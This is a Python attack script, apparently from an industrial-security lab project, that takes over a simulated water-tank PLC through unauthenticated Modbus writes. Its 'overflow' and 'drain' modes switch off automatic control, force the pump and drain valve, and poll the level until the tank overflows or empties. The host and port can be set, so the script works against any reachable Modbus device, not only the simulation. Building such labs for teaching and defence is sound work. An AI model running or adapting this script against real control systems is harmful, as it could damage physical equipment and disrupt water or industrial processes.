"""Attacks the PLC with normal Modbus writes. No exploit needed since Modbus has no auth.

overflow: manual mode, drain shut, pump forced on  -> tank overflows
drain:    manual mode, drain open, pump forced off -> tank runs dry

Only meant for the local simulation in this repo.

    python -m aquaguard.attacker overflow
    python -m aquaguard.attacker drain
"""

from __future__ import annotations

import argparse
import time

from pymodbus.client import ModbusTcpClient

from aquaguard import config
from aquaguard.tank_sim import WaterTank

ATTACKS = ("overflow", "drain")


def read_level(client: ModbusTcpClient) -> int:
    return client.read_holding_registers(address=config.REG_LEVEL, count=1).registers[0]


def overflow_attack(client: ModbusTcpClient, max_seconds: int) -> None:
    print("[attacker] Disabling automatic control, shutting drain, forcing pump ON")
    client.write_coil(config.COIL_AUTO, False)   # take the controller out of the loop
    client.write_coil(config.COIL_VALVE, False)  # nothing drains, so it fills faster
    client.write_coil(config.COIL_PUMP, True)

    for _ in range(max_seconds):
        level = read_level(client)
        print(f"[attacker] level = {level} L")
        if level >= WaterTank.CAPACITY:
            print("[attacker] Tank at capacity: overflow achieved.")
            return
        time.sleep(config.SCAN_INTERVAL_S)


def drain_attack(client: ModbusTcpClient, max_seconds: int) -> None:
    print("[attacker] Disabling automatic control, opening drain, forcing pump OFF")
    client.write_coil(config.COIL_AUTO, False)
    client.write_coil(config.COIL_VALVE, True)
    client.write_coil(config.COIL_PUMP, False)   # never refill

    for _ in range(max_seconds):
        level = read_level(client)
        print(f"[attacker] level = {level} L")
        if level <= 0:
            print("[attacker] Tank empty: process would run dry.")
            return
        time.sleep(config.SCAN_INTERVAL_S)


def main() -> None:
    parser = argparse.ArgumentParser(description="Attack the simulated PLC over Modbus.")
    parser.add_argument("attack", nargs="?", default="overflow", choices=ATTACKS)
    parser.add_argument("--host", default=config.PLC_HOST)
    parser.add_argument("--port", type=int, default=config.PLC_PORT)
    parser.add_argument("--max-seconds", type=int, default=40)
    args = parser.parse_args()

    client = ModbusTcpClient(args.host, port=args.port)
    if not client.connect():
        raise SystemExit(f"Could not reach the PLC at {args.host}:{args.port}.")
    print(f"[attacker] Connected with no credentials. Running '{args.attack}' attack.\n")

    try:
        if args.attack == "drain":
            drain_attack(client, args.max_seconds)
        else:
            overflow_attack(client, args.max_seconds)
    finally:
        client.close()


if __name__ == "__main__":
    main()
